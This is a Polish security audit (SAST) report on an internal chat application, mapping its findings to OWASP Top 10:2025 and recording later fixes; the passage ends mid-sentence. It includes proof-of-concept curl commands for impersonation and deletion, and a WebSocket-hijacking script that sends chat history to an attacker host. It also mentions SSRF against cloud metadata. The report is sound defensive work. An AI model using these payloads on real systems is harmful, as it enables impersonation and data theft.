# CorporateChat – raport SAST (OWASP Top 10)

| | |
|---|---|
| Data | 2026-11-17 |
| Zakres | `main.py`, `services.py`, `models.py`, `database.py`, `schemas.py`, `static/index.html`, `requirements*.txt`, stan repozytorium na commicie `772c89b` |
| Metoda | Ręczny przegląd kodu źródłowego (white-box) z perspektywy atakującego, każde znalezisko potwierdzone lokalnym PoC (`TestClient` na tymczasowych bazach, bez dotykania `users.db` / `messages.db`) |
| Klasyfikacja | OWASP Top 10:2025, w nawiasie odpowiednik z wersji 2021 |
| Skala | Krytyczna / Wysoka / Średnia / Niska / Informacyjna (ocena ekspercka w kontekście firmowego czatu w sieci wewnętrznej) |

## Podsumowanie dla zarządu

Aplikacja **nie ma żadnego uwierzytelniania**: tożsamość użytkownika to dowolny tekst wpisany w nagłówek
`X-Username` albo w parametr `?username=` WebSocketu. Każdy, kto ma dostęp sieciowy do serwera, może
czytać wszystkie pokoje, pisać i usuwać wiadomości w imieniu dowolnej osoby oraz usuwać cudze pokoje.
Dodatkowo nick `system` pozwala usunąć pokoje domyślne, które według README są nieusuwalne.

W obecnym stanie aplikacja **nie nadaje się do przechowywania informacji firmowych**, nawet w sieci
wewnętrznej. Bez wdrożenia uwierzytelniania (punkt 1 planu naprawy) pozostałe poprawki mają ograniczoną wartość.

> **Aktualizacja 2026-11-28:** luki zostały naprawione – zestawienie mechanizmów i testów jest w sekcji
> [Status naprawy](#status-naprawy-2026-11-28). Opisy znalezisk poniżej dotyczą stanu sprzed naprawy (commit `772c89b`).

| Kategoria OWASP 2025 | Znaleziska | Najwyższa ocena |
|---|---|---|
| A01 Broken Access Control | 5 | Krytyczna |
| A02 Security Misconfiguration | 3 | Wysoka |
| A03 Software Supply Chain Failures | 1 | Średnia |
| A04 Cryptographic Failures | 2 | Wysoka |
| A05 Injection | 1 (+ wyniki negatywne) | Niska |
| A06 Insecure Design | 4 | Wysoka |
| A07 Authentication Failures | 1 | Krytyczna |
| A08 Software or Data Integrity Failures | 1 | Średnia |
| A09 Security Logging and Alerting Failures | 1 | Średnia |
| A10 Mishandling of Exceptional Conditions | 3 | Średnia |

---

## A07:2025 Authentication Failures (2021: A07 Identification and Authentication Failures)

### A07-1. Brak uwierzytelniania – tożsamość deklarowana przez klienta · **Krytyczna**

- **Gdzie:** `main.py:110, 115, 133, 149, 156` (`x_username: str = Header("")`), `main.py:163` (`username` z query stringu WebSocketu), `services.py:93-98` (`_existing_user` sprawdza tylko, czy nick istnieje).
- **Opis:** serwer przyjmuje nick od klienta bez hasła, tokenu ani sesji. „Uwierzytelnienie” to sprawdzenie, czy taki nick już jest w bazie. Nicki wszystkich użytkowników są publiczne (`GET /rooms` zwraca właściciela, `GET /rooms/{room}/members` członków, historia – autorów).
- **PoC (potwierdzone):**
  ```bash
  # właściciel pokoju jest jawny
  curl -s http://127.0.0.1:8000/rooms
  # pisanie jako prezes
  curl -X POST http://127.0.0.1:8000/rooms/zarzad/messages -H "X-Username: prezes" \
       -H "Content-Type: application/json" -d '{"text":"Zatwierdzam przelew"}'      # 201
  # usunięcie pokoju jako właściciel
  curl -X DELETE http://127.0.0.1:8000/rooms/zarzad -H "X-Username: prezes"         # 204
  ```
- **Wpływ:** pełne podszycie się pod dowolnego pracownika (fałszywe polecenia, socjotechnika typu CEO fraud), niszczenie danych, brak niezaprzeczalności.
- **CWE:** CWE-306 Missing Authentication for Critical Function, CWE-287 Improper Authentication.
- **Naprawa:** logowanie przez firmowe SSO (OIDC/SAML, np. Entra ID / Keycloak) albo co najmniej hasła (Argon2id) + sesja w ciasteczku `HttpOnly; Secure; SameSite=Lax` lub krótkotrwały JWT. Tożsamość brać wyłącznie z sesji/tokenu, nigdy z nagłówka ani parametru ustawianego przez klienta. WebSocket uwierzytelniać ciasteczkiem sesji lub jednorazowym ticketem, nie nickiem w URL.

---

## A01:2025 Broken Access Control (2021: A01)

### A01-1. Nick `system` omija ochronę pokoi domyślnych · **Krytyczna**

- **Gdzie:** `services.py:93-98` (`_existing_user`) vs `services.py:118-121` (blokada nicku `system` tylko w `get_or_create_user`); `services.py:151-155`.
- **Opis:** zastrzeżenie nicku `system` działa tylko przy zakładaniu konta. `_existing_user` (używane przy usuwaniu pokoju i wiadomości) go nie blokuje, a użytkownik `system` istnieje w bazie (tworzy go `seed`) i jest właścicielem pokoi domyślnych. README (`README.md:18`) twierdzi, że pokoi domyślnych nie da się usunąć – to nieprawda.
- **PoC (potwierdzone):** `curl -X DELETE http://127.0.0.1:8000/rooms/general -H "X-Username: system"` → `204`, pokój `general` i cała jego historia znikają (pokój wraca pusty dopiero po restarcie, z `seed`).
  Analogicznie `DELETE /messages/{id}` z `X-Username: system` usuwa dowolną wiadomość w pokojach domyślnych.
- **CWE:** CWE-863 Incorrect Authorization.
- **Naprawa:** odrzucać `system` w `normalize_username` (jednym miejscu dla wszystkich ścieżek) i jawnie oznaczyć pokoje domyślne flagą `protected`, sprawdzaną w `delete_room`. Dodać test regresyjny.

### A01-2. Odczyt wszystkich pokoi bez tożsamości i bez członkostwa · **Wysoka**

- **Gdzie:** `main.py:138-145` (`GET /rooms/{room}/messages`), `main.py:122-129` (`GET /rooms/{room}/members`), `main.py:104-106`.
- **Opis:** historia i lista członków nie wymagają ani nicku, ani członkostwa. Pokoje „projektowe” nie mają żadnej poufności.
- **PoC (potwierdzone):** `curl http://127.0.0.1:8000/rooms/zarzad/messages` (bez nagłówków) → `200` z treścią „Plan zwolnień Q1”.
- **CWE:** CWE-862 Missing Authorization.
- **Naprawa:** wymagać zalogowanego użytkownika i członkostwa w pokoju do odczytu historii, członków i do połączenia WebSocket.

### A01-3. Samodzielne dołączanie – kontrola członkostwa jest pozorna · **Wysoka**

- **Gdzie:** `services.py:168-175` (`join_room`), `main.py:132-135`, `main.py:167` (WebSocket automatycznie dodaje członkostwo).
- **Opis:** reguła „pisać mogą tylko członkowie” (`services.py:201-202`) jest nieskuteczna, bo każdy może się sam dopisać do dowolnego pokoju przez `POST /rooms/{room}/join` albo samo połączenie WebSocket. Nie ma pokoi prywatnych, zaproszeń ani akceptacji przez właściciela.
- **CWE:** CWE-285 Improper Authorization.
- **Naprawa:** model uprawnień: pokoje publiczne/prywatne, dołączanie do prywatnych tylko na zaproszenie lub po akceptacji właściciela; role (owner/member).

### A01-4. Cross-Site WebSocket Hijacking (brak weryfikacji `Origin`) · **Wysoka**

- **Gdzie:** `main.py:162-164` – `ws.accept()` bez sprawdzenia nagłówka `Origin`.
- **Opis:** WebSocket nie podlega Same-Origin Policy ani CORS. Dowolna strona internetowa otwarta przez pracownika może połączyć się z czatem w sieci wewnętrznej (`ws://chat.intranet/ws/...`), odczytać historię dowolnego pokoju i wysłać ją na zewnątrz – serwer nie musi być wystawiony do internetu.
- **PoC (potwierdzone):** połączenie z nagłówkiem `Origin: https://evil.example` zostaje zaakceptowane, a pierwszą ramką jest historia pokoju.
  ```html
  <!-- na stronie atakującego -->
  <script>
  const ws = new WebSocket("ws://chat.intranet:8000/ws/zarzad?username=ofiara");
  ws.onmessage = e => fetch("https://evil.example/c", {method: "POST", body: e.data});
  </script>
  ```
- **CWE:** CWE-1385 Missing Origin Validation in WebSockets.
- **Naprawa:** w `websocket_endpoint` przed `accept()` porównywać `ws.headers.get("origin")` z listą dozwolonych originów i zamykać połączenie (`1008`) przy niezgodności; docelowo uwierzytelnianie WS ciasteczkiem `SameSite`.

### A01-5. IDOR i enumeracja wiadomości · **Niska** (samodzielnie) / Krytyczna (w połączeniu z A07-1)

- **Gdzie:** `main.py:155-159`, `services.py:209-215`.
- **Opis:** identyfikatory wiadomości są sekwencyjne, a autor każdej wiadomości jest jawny w historii – w połączeniu z A07-1 atakujący usuwa dowolną wiadomość, wstawiając nick autora. Dodatkowo kolejność sprawdzeń (najpierw istnienie, potem uprawnienia) zdradza istnienie wiadomości w pokojach, do których ktoś nie ma dostępu.
- **PoC (potwierdzone):** `DELETE /messages/9999` jako obcy → `404`, `DELETE /messages/1` jako obcy → `403`.
- **CWE:** CWE-639 Authorization Bypass Through User-Controlled Key, CWE-204 Observable Response Discrepancy.
- **Naprawa:** po wdrożeniu uwierzytelniania najpierw sprawdzać uprawnienia, a dla braku dostępu zwracać `404`.

---

## A02:2025 Security Misconfiguration (2021: A05)

### A02-1. Brak walidacji nagłówka `Host` – DNS rebinding · **Wysoka**

- **Gdzie:** `main.py:85` – brak `TrustedHostMiddleware`.
- **Opis:** serwer odpowiada na dowolny `Host`. Atakujący z domeną o krótkim TTL może przepiąć ją na `127.0.0.1` lub adres intranetowy i z przeglądarki ofiary wykonywać pełne żądania REST (odczyt, `POST`, `DELETE`) jako własne origin – omija to SOP. Ponieważ aplikacja nie ma uwierzytelniania (A07-1), nic więcej nie jest potrzebne. Ten scenariusz dotyczy też domyślnego uruchomienia na `127.0.0.1` z README.
- **PoC (potwierdzone):** `GET /rooms` z `Host: attacker.example` → `200`.
- **CWE:** CWE-346 Origin Validation Error.
- **Naprawa:** `app.add_middleware(TrustedHostMiddleware, allowed_hosts=["chat.firma.local", "127.0.0.1", "localhost"])`.

### A02-2. Brak nagłówków bezpieczeństwa · **Średnia**

- **Gdzie:** `main.py:93-95` i wszystkie odpowiedzi.
- **Opis:** brak `Content-Security-Policy`, `X-Frame-Options`/`frame-ancestors`, `X-Content-Type-Options`, `Referrer-Policy`, `Strict-Transport-Security`. Interfejs można osadzić w ramce (clickjacking przycisku „Usuń pokój”), a ewentualny przyszły XSS nie będzie ograniczony przez CSP. Inline `<script>` i `<style>` w `static/index.html` utrudniają włączenie ścisłego CSP.
- **PoC (potwierdzone):** odpowiedź `GET /` nie zawiera żadnego z tych nagłówków.
- **CWE:** CWE-1021 Improper Restriction of Rendered UI Layers, CWE-693 Protection Mechanism Failure.
- **Naprawa:** middleware dodające nagłówki; przenieść JS/CSS do plików i ustawić `Content-Security-Policy: default-src 'self'; connect-src 'self'; frame-ancestors 'none'`.

### A02-3. Publiczna dokumentacja API · **Niska**

- **Gdzie:** `main.py:85` – domyślne `docs_url`, `redoc_url`, `openapi_url`.
- **Opis:** `/docs`, `/redoc` i `/openapi.json` są dostępne bez logowania i podają atakującemu kompletną mapę API wraz z formularzem do wysyłania żądań.
- **PoC (potwierdzone):** `/docs` → `200`, `/openapi.json` → `200`.
- **CWE:** CWE-200 Exposure of Sensitive Information.
- **Naprawa:** `FastAPI(docs_url=None, redoc_url=None, openapi_url=None)` na produkcji (sterowane zmienną środowiskową).

---

## A03:2025 Software Supply Chain Failures (2021: A06 Vulnerable and Outdated Components)

### A03-1. Niezablokowane wersje zależności, brak SCA · **Średnia**

- **Gdzie:** `requirements.txt` (`fastapi`, `uvicorn[standard]`, `sqlalchemy>=2.0`), `requirements-dev.txt`.
- **Opis:** brak przypiętych wersji, pliku blokady i skrótów (`--require-hashes`). Każda instalacja może pobrać inną wersję, w tym przejętą lub podatną (atak na łańcuch dostaw PyPI). W repozytorium nie ma skanowania zależności (pip-audit, Dependabot). Obecnie zainstalowane: FastAPI 0.162.0, Starlette 1.9.0, Uvicorn 0.54.0, SQLAlchemy 2.1.6, Pydantic 2.14.1.
- **CWE:** CWE-1357 Reliance on Insufficiently Trustworthy Component, CWE-494 Download of Code Without Integrity Check.
- **Naprawa:** `pip-compile --generate-hashes` (pip-tools) lub `uv lock`; `pip-audit` i Dependabot w CI.
- **Na plus:** frontend nie ładuje żadnych skryptów z CDN.

---

## A04:2025 Cryptographic Failures (2021: A02)

### A04-1. Transmisja otwartym tekstem (HTTP / `ws://`) · **Wysoka** przy wdrożeniu sieciowym

- **Gdzie:** `main.py:195` (`uvicorn.run` bez TLS), README zaleca dostęp przez `http://`.
- **Opis:** wiadomości, nicki i operacje administracyjne idą bez szyfrowania. W sieci firmowej (Wi-Fi, VPN split tunneling) można je podsłuchać i modyfikować (MITM). Po wdrożeniu logowania to samo dotyczyłoby haseł i tokenów sesji.
- **CWE:** CWE-319 Cleartext Transmission of Sensitive Information.
- **Naprawa:** TLS na reverse proxy (nginx/Caddy/Traefik) lub `uvicorn --ssl-keyfile/--ssl-certfile`, HSTS, wymuszone `wss://`. Domyślne `host="127.0.0.1"` jest dobrym wyborem – zostawić.

### A04-2. Dane w spoczynku bez szyfrowania · **Średnia**

- **Gdzie:** `database.py:15-16` – `users.db` i `messages.db` w katalogu roboczym.
- **Opis:** pliki SQLite przechowują całą historię otwartym tekstem, z domyślnymi uprawnieniami systemu plików, ścieżką zależną od katalogu, z którego uruchomiono serwer. Kopia zapasowa lub dostęp do dysku = pełny wyciek. (Plus: `*.db` jest w `.gitignore`.)
- **CWE:** CWE-311 Missing Encryption of Sensitive Data.
- **Naprawa:** szyfrowanie wolumenu (BitLocker/LUKS) lub SQLCipher; bezwzględna ścieżka poza katalogiem kodu, uprawnienia `0600` tylko dla konta usługi; docelowo PostgreSQL z kontrolą dostępu.

---

## A05:2025 Injection (2021: A03)

### A05-1. Znaki sterujące Unicode w treści wiadomości (spoofing) · **Niska**

- **Gdzie:** `services.py:193-198` – walidowana jest tylko długość.
- **Opis:** treść może zawierać `U+202E` (RIGHT-TO-LEFT OVERRIDE), znaki zerowej szerokości itp. Przykład `plik‮gpj.exe` wyświetla się jako `plikexe.jpg` – klasyczny spoofing nazw plików i linków w czacie.
- **PoC (potwierdzone):** wiadomość z `U+202E` → `201`.
- **CWE:** CWE-451 User Interface Misrepresentation of Critical Information.
- **Naprawa:** odrzucać lub usuwać znaki kategorii `Cf` (poza dozwolonymi, np. ZWJ w emoji) i normalizować NFC.

### Wyniki negatywne (sprawdzone, brak podatności)

- **SQL Injection:** wszystkie zapytania przez SQLAlchemy ORM/Core z parametrami (`select(...).where(...)`), brak `text()` i formatowania SQL stringami.
- **XSS:** frontend wstawia dane wyłącznie przez `textContent` / `createTextNode`; `innerHTML` służy tylko do czyszczenia (`= ""`). Selektor `data-id` używa liczbowego `id` z serwera.
- **Path traversal:** brak `StaticFiles`; `FileResponse` serwuje stałą ścieżkę `static/index.html`.
- **Wstrzyknięcia w nagłówki/nicki:** nick i nazwa pokoju walidowane białą listą ASCII (`services.py:20-21`).

---

## A06:2025 Insecure Design (2021: A04)

### A06-1. Brak limitów zasobów i rate limitingu · **Wysoka**

- **Gdzie:** wszystkie endpointy; `main.py:179-188` (pętla WebSocket), `services.py:118-127`, `services.py:136-148`.
- **Opis:** brak limitu liczby wiadomości, pokoi, kont i połączeń na klienta. Brak limitu rozmiaru ciała żądania (Uvicorn domyślnie nie ogranicza) i rozmiaru ramki WS (domyślnie 16 MB – walidacja 2000 znaków działa dopiero po odebraniu całej ramki). Każda wiadomość to zapis do SQLite i broadcast do wszystkich połączonych.
- **PoC (potwierdzone):** 300 wiadomości po 2000 znaków z jednego nicku – wszystkie przyjęte; 300 kont `bot0…bot299` – wszystkie utworzone.
- **CWE:** CWE-770 Allocation of Resources Without Limits or Throttling.
- **Naprawa:** rate limiting per użytkownik/IP (np. `slowapi`, limit wiadomości na WS w oknie czasowym), `--ws-max-size 65536`, limit ciała na proxy, limit pokoi na użytkownika, rejestracja tylko przez SSO.

### A06-2. Blokujące operacje na bazie w pętli zdarzeń · **Średnia**

- **Gdzie:** `main.py:115-119, 149-152, 156-159` (`async def` z synchroniczną sesją SQLAlchemy), `main.py:166-169, 183-184` (WebSocket).
- **Opis:** synchroniczne zapytania wykonywane w `async def` blokują całą pętlę zdarzeń. Jeden wolny zapis (np. blokada SQLite przy równoległych zapisach) zatrzymuje obsługę wszystkich użytkowników – wzmacnia A06-1 do pełnego DoS.
- **CWE:** CWE-400 Uncontrolled Resource Consumption.
- **Naprawa:** zwykłe `def` dla endpointów bez `await` albo `await run_in_threadpool(...)`; docelowo `AsyncSession` (`aiosqlite`/`asyncpg`).

### A06-3. Nicki rozróżniane wielkością liter (podszycie wizualne) · **Średnia**

- **Gdzie:** `services.py:58-62, 72-73` – nazwy pokoi są normalizowane do małych liter, nicki nie.
- **Opis:** `prezes`, `Prezes`, `PREZES` i `prezes.` to różne konta. Nawet po wdrożeniu haseł atakujący może założyć konto łudząco podobne do przełożonego.
- **PoC (potwierdzone):** `POST /users {"username":"Prezes"}` obok istniejącego `prezes` → `200`.
- **CWE:** CWE-1007 Insufficient Visual Distinction of Homoglyphs.
- **Naprawa:** unikalność nicku bez rozróżniania wielkości liter (`func.lower` + indeks unikalny); docelowo nazwa wyświetlana z katalogu firmowego (SSO).

### A06-4. Dwie bazy bez wspólnej transakcji · **Niska**

- **Gdzie:** `services.py:151-161` (`delete_room`), `database.py:47-51`.
- **Opis:** usunięcie pokoju kasuje wiadomości w `messages.db` i pokój w `users.db` w jednym `commit()`, ale to dwie niezależne transakcje SQLite (brak 2PC). Awaria między nimi zostawia niespójny stan, np. pokój bez historii albo wiadomości osierocone; dla osieroconej wiadomości `message.room` to `None`, więc `message_to_dict` (`services.py:226`) i `delete_message` (`services.py:214`) kończą się błędem 500.
- **CWE:** CWE-662 Improper Synchronization.
- **Naprawa:** jedna baza z kluczami obcymi albo kolejność „najpierw dane podrzędne” + zadanie sprzątające osierocone rekordy i obsługa `room is None`.

---

## A08:2025 Software or Data Integrity Failures (2021: A08)

### A08-1. Trwałe usuwanie bez śladu i brak niezaprzeczalności · **Średnia**

- **Gdzie:** `services.py:151-161`, `services.py:209-219` (`db.delete`, `delete(Message)`).
- **Opis:** wiadomości i pokoje są kasowane fizycznie. W połączeniu z A07-1 każdy może zatrzeć dowody (np. treść polecenia przelewu) – brak wersji, kosza ani podpisu autora. Integralność historii nie jest w żaden sposób chroniona. W firmie może to też naruszać wymogi retencji (archiwizacja korespondencji).
- **CWE:** CWE-345 Insufficient Verification of Data Authenticity.
- **Naprawa:** soft delete (`deleted_at`, `deleted_by`) z zachowaniem treści dla audytu i okresem retencji; autor wiadomości ustalany po stronie serwera z uwierzytelnionej sesji.

---

## A09:2025 Security Logging and Alerting Failures (2021: A09)

### A09-1. Brak logów zdarzeń bezpieczeństwa · **Średnia**

- **Gdzie:** cały kod – brak modułu `logging`; jedynym śladem jest access log Uvicorna (bez tożsamości użytkownika).
- **Opis:** nie są rejestrowane: tworzenie kont, tworzenie i usuwanie pokoi, usuwanie wiadomości (z treścią), odmowy dostępu (`403`), odrzucone połączenia WS, zalewanie wiadomościami. Atak z A01-1 (usunięcie `general` jako `system`) nie zostawia żadnego śladu i jest nie do zbadania po fakcie.
- **CWE:** CWE-778 Insufficient Logging.
- **Naprawa:** ustrukturyzowane logi audytowe (JSON: czas, użytkownik, IP, akcja, obiekt, wynik) wysyłane do SIEM; alerty na serie `403`, masowe usuwanie i użycie zastrzeżonych nicków. Nie logować treści wiadomości poza dziennikiem audytu z kontrolą dostępu.

---

## A10:2025 Mishandling of Exceptional Conditions (nowa kategoria w 2025)

### A10-1. Wyścig check-then-insert kończy się błędem 500 · **Średnia**

- **Gdzie:** `services.py:118-127` (`get_or_create_user`), `services.py:136-148` (`create_room`), `services.py:168-175` (`join_room`).
- **Opis:** najpierw `SELECT`, potem `INSERT` bez obsługi `IntegrityError`. Równoległe żądania z tym samym nickiem/pokojem dają nieobsłużony wyjątek. W WebSocket (`main.py:165-172`) łapany jest tylko `DomainError`, więc ten sam wyjątek zrywa połączenie kodem 1011.
- **PoC (potwierdzone):** 8 równoległych `POST /users` z tym samym nickiem → odpowiedzi `200` i `500` (w 2. próbie).
- **CWE:** CWE-367 TOCTOU Race Condition, CWE-755 Improper Handling of Exceptional Conditions.
- **Naprawa:** łapać `IntegrityError`, robić `rollback()` i ponownie odczytywać rekord (albo `INSERT ... ON CONFLICT DO NOTHING`); mapować na `409`.

### A10-2. Nieobsłużony wyjątek w pętli WebSocket zostawia „ducha” w menedżerze połączeń · **Niska**

- **Gdzie:** `main.py:179-191`.
- **Opis:** `except` obejmuje tylko `WebSocketDisconnect` i `RuntimeError`. Każdy inny wyjątek z `post_message` (np. `OperationalError: database is locked` pod obciążeniem, osierocony pokój z A06-4) wychodzi z pętli bez `manager.disconnect()`. Połączenie zostaje w `manager.active`: zawyżony licznik online, użytkownik widoczny jako aktywny, wycieki pamięci przy powtarzaniu (można to wywoływać celowo razem z A06-1). Wniosek z analizy kodu, nie odtworzony w PoC.
- **CWE:** CWE-755, CWE-404 Improper Resource Shutdown or Release.
- **Naprawa:** `manager.disconnect()` w bloku `finally`; logowanie nieoczekiwanych wyjątków.

### A10-3. Ciche połykanie błędów · **Niska**

- **Gdzie:** `main.py:48-49` i `main.py:55-56` (`except Exception: pass` / bez logu), `main.py:189` (`RuntimeError` traktowany jak rozłączenie).
- **Opis:** zbyt szerokie `except` ukrywają błędy programistyczne i sygnały ataku (np. masowe zrywanie połączeń); w połączeniu z A09-1 operator nie ma żadnej informacji, że coś jest nie tak.
- **CWE:** CWE-396 Declaration of Catch for Generic Exception, CWE-390 Detection of Error Condition Without Action.
- **Naprawa:** łapać konkretne wyjątki i logować pozostałe na poziomie `warning`/`error`.

---

## Status naprawy (2026-11-28)

Naprawa według planu poniżej. Każde znalezisko ma test automatyczny w `tests/test_security_owasp.py`
(identyfikator w nazwie testu); wszystkie testy przechodzą, żaden nie jest już oznaczony `known_vuln` (opis: `testing.md`).
„Częściowo” oznacza, że kod robi swoją część, a reszta zależy od wdrożenia (Faza 3).

| Znalezisko | Status | Mechanizm naprawy | Gdzie |
|---|---|---|---|
| A07-1 Brak uwierzytelniania | Naprawione | Konta z hasłem (Argon2id, 12-128 znaków, po co najmniej 2 wielkie i małe litery, cyfry i znaki specjalne), sesja w ciasteczku `HttpOnly; SameSite=Strict` (`Secure` przez HTTPS), w bazie tylko skrót SHA-256 tokenu, wygasanie po 12 h, nowy token przy logowaniu, wylogowanie unieważnia sesję i zamyka jej WebSockety. Tożsamość wyłącznie z sesji – `X-Username` i `?username=` są ignorowane. Ten sam komunikat i czas odpowiedzi dla złego nicku i hasła. Od 2026-11-28 także SSO przez OpenID Connect (Keycloak, Authentik): Authorization Code + PKCE, weryfikacja `id_token` (podpis z JWKS, `iss`, `aud`, `exp`, `nonce`), konto rozpoznawane po (`iss`, `sub`) bez przejmowania kont lokalnych; logowanie hasłem można wyłączyć (`LOCAL_LOGIN=0`) | `security.py`, `services.py` (`register_user`, `authenticate`, `login_with_identity`, sesje), `oidc.py`, `main.py` (`current_user`, `/auth/sso/*`) |
| A01-1 Nick `system` | Naprawione | Zastrzeżone nicki blokowane w `normalize_username` (jedno miejsce dla wszystkich ścieżek, bez względu na wielkość liter); konto `system` bez hasła – nie da się na nie zalogować; pokoje domyślne z flagą `is_protected`, sprawdzaną w `delete_room` nawet dla sesji konta `system` | `services.py`, `models.py` |
| A01-2 Odczyt bez autoryzacji | Naprawione | Wszystkie dane pokoi wymagają sesji; historia, lista członków i WebSocket – członkostwa | `services.py` (`_require_member`) |
| A01-3 Pozorne członkostwo | Naprawione | Pokoje prywatne (`private: true`): niewidoczne dla obcych, samodzielne dołączenie odrzucane (`403`, WebSocket `4403`), członków dodaje właściciel (`POST /rooms/{room}/members`) | `services.py` (`join_room`, `add_member`) |
| A01-4 Cross-Site WebSocket Hijacking | Naprawione | `Origin` musi zgadzać się z `Host` – inaczej odmowa przed `accept()` (HTTP 403). Ta sama kontrola dla `POST`/`DELETE` (CSRF), dodatkowo ciasteczko `SameSite=Strict` | `main.py` (`is_same_origin`, `security_middleware`) |
| A01-5 IDOR i enumeracja | Naprawione | Najpierw uprawnienia: osoba spoza pokoju dostaje `404` tak jak dla nieistniejącej wiadomości; autor zawsze z sesji | `services.py` (`delete_message`) |
| A02-1 DNS rebinding | Naprawione | `TrustedHostMiddleware` z listą `ALLOWED_HOSTS` (obcy `Host` → `400`) | `main.py` |
| A02-2 Nagłówki bezpieczeństwa | Naprawione | CSP `default-src 'self'; script-src 'self'; frame-ancestors 'none'…` (bez `unsafe-inline` – JS i CSS przeniesione do `static/app.js` i `static/style.css`), `X-Frame-Options: DENY`, `nosniff`, `Referrer-Policy: no-referrer`, `Permissions-Policy`, COOP/CORP, HSTS przez HTTPS, `Cache-Control: no-store` dla API | `main.py` (`security_middleware`), `static/` |
| A02-3 Publiczna dokumentacja API | Naprawione | `/docs`, `/redoc`, `/openapi.json` wyłączone; włącza je tylko `ENABLE_API_DOCS=1` | `main.py` |
| A03-1 Zależności | Naprawione | Wersje bezpośrednich zależności przypięte (`==`); pliki blokady z hashami SHA-256 całych drzew zależności – `requirements.lock` (obraz Dockera i CI) i `requirements-dev.lock` (narzędzia testowe w CI), zawsze `--require-hashes`; Dependabot; `pip-audit` obu plików i Trivy w potoku CI/CD (wynik 2026-12-18: brak znanych podatności) | `requirements*.txt`, `requirements*.lock`, `.github/` |
| A04-1 Transmisja otwartym tekstem | Częściowo | Kod: TLS przez `SSL_CERTFILE`/`SSL_KEYFILE`, HSTS i ciasteczko `Secure` przez HTTPS, `wss://` pod HTTPS, domyślnie tylko `127.0.0.1`. TLS na serwerze to część wdrożenia (reverse proxy) | `main.py`, README |
| A04-2 Dane w spoczynku | Częściowo | Pliki baz obok kodu (nie w katalogu roboczym), uprawnienia `0600`; w bazie hash hasła i skrót tokenu zamiast sekretów. Szyfrowanie wolumenu to część wdrożenia | `database.py` |
| A05-1 Znaki sterujące Unicode | Naprawione | Normalizacja NFC i usuwanie znaków `Cc`/`Cf`/`Co`/`Cs` (m.in. RLO, LRI, ZWSP, BOM, NUL) z wiadomości i opisów; zostaje ZWJ (emoji złożone) i nowa linia | `services.py` (`clean_text`) |
| A06-1 Brak limitów | Naprawione | Limity w oknie czasowym (`429`): wiadomości REST i WebSocket, rejestracja, logowanie, tworzenie pokoi; ciało żądania do 64 KiB (`413`, także bez `Content-Length`), ramka WebSocket do 64 KiB. Limity w pamięci procesu – przy wielu instancjach przenieść na proxy | `security.py` (`RateLimiter`), `main.py` |
| A06-2 Blokowanie pętli zdarzeń | Naprawione | W `async def` brak zapytań do bazy – wykonuje je `run_in_threadpool`; pozostałe endpointy to zwykłe `def` | `main.py` |
| A06-3 Nicki a wielkość liter | Naprawione | Unikalny indeks na `lower(username)`, wyszukiwanie bez względu na wielkość liter (`Prezes` obok `prezes` → `409`) | `models.py`, `services.py` |
| A06-4 Dwie bazy bez transakcji | Naprawione | Kolejność: najpierw pokój, potem jego wiadomości; osierocona wiadomość daje `404` zamiast `500`; przy starcie `hide_orphaned_messages` ukrywa wiadomości bez pokoju; `AUTOINCREMENT` – nowy pokój nie dostaje identyfikatora usuniętego | `services.py`, `models.py` |
| A08-1 Trwałe usuwanie | Naprawione | Usuwanie logiczne (`deleted_at`, `deleted_by`): wiadomość znika z czatu, zostaje w bazie. Archiwum `archive.db` (2026-12-13): wiadomości starsze niż 30 dni (w czacie tylko do odczytu) i wiadomości usuniętych pokoi (niewidoczne) – przenoszone, nie kasowane. Okres retencji archiwum do ustalenia z polityką firmy | `services.py`, `models.py` |
| A09-1 Brak logów | Naprawione | Dziennik audytu `corporatechat.audit` (JSON: zdarzenie, użytkownik, IP, obiekt): rejestracja, logowanie i nieudane logowanie, wylogowanie, tworzenie i usuwanie pokoi, dodanie członka, usunięcie wiadomości, odmowy `401` (z nieważną sesją) / `403`, limity `429`, odrzucone WebSockety i żądania CSRF. Odmowy na poziomie `WARNING`; bez treści wiadomości | `security.py` (`audit`), `main.py` |
| A10-1 Wyścig check-then-insert | Naprawione | `IntegrityError` przechwytywany, `rollback()` i `409` (rejestracja, pokój, dodanie członka; dołączenie jest idempotentne) | `services.py` (`_commit_or_conflict`) |
| A10-2 „Duch” w menedżerze połączeń | Naprawione | `manager.disconnect()` w `finally`; nieoczekiwany wyjątek logowany i zamknięcie kodem `1011`; menedżer połączeń chroniony blokadą (czytany też z puli wątków) | `main.py` (`websocket_endpoint`, `ConnectionManager`) |
| A10-3 Ciche połykanie błędów | Naprawione | Każde szerokie `except` loguje błąd; `RuntimeError` nie jest już traktowany jak rozłączenie; nieobsłużony błąd HTTP zwraca JSON `500` bez szczegółów | `main.py` |

**Uwaga przy wdrażaniu SSO (2026-11-28):** Authlib 1.9 przy domyślnych ustawieniach sprawdza w `id_token` tylko `iss`
– claim `aud` weryfikuje dopiero z jawną regułą. Test `test_sso_invalid_token_is_rejected[wrong-audience]` wykazał,
że bez niej przechodził token wydany dla innej aplikacji (`aud` bez naszego client_id). Reguły `iss`/`aud`/`sub`
przekazuje teraz `oidc.id_token_rules` (OIDC Core 3.1.3.7; CWE-287).

**Panel administratora (2026-11-28):** nowa powierzchnia ataku, zabezpieczona od początku: konto administratora tylko
z jednorazowym kluczem instalacyjnym (konsola serwera, w bazie skrót), osobna sesja panelu z ponownym podaniem hasła
(ciasteczko tylko dla `/admin`, 15 min bezczynności, maks. 4 h), kontrola roli przy każdym żądaniu (A01), limity prób
(A07), opcjonalna lista sieci `ADMIN_ALLOWED_NETWORKS`, kontrola `Origin` (CSRF), dziennik audytu (A09), sekret klienta
OIDC w bazie zaszyfrowany (A04). Test połączenia z dostawcą wysyła żądanie z serwera pod adres podany przez administratora
(ryzyko SSRF, CWE-918) – ograniczone do `https://` (lub localhost), metody GET pod `.well-known`, bez przekierowań,
z limitem czasu i bez zwracania surowej odpowiedzi. Testy: `tests/test_admin.py`.

**Blind SSRF przez adres dostawcy (2026-12-18):** walidacja `_require_https` przepuszczała każdy adres `https://` i nie
sprawdzała, na jaki adres IP rozwiązuje się nazwa – administrator panelu (lub przejęta sesja panelu) mógł kierować serwer
do sieci wewnętrznej, usług na localhost i metadanych chmury (`169.254.169.254`), także przez logowanie SSO, w którym
Authlib pobiera konfigurację, token i JWKS spod adresów z odpowiedzi dostawcy. Naprawa w `oidc.py`: dla dostawcy z panelu
wszystkie żądania (test połączenia i Authlib) idą przez `GuardedTransport` – nazwa rozwiązywana przy połączeniu, każdy
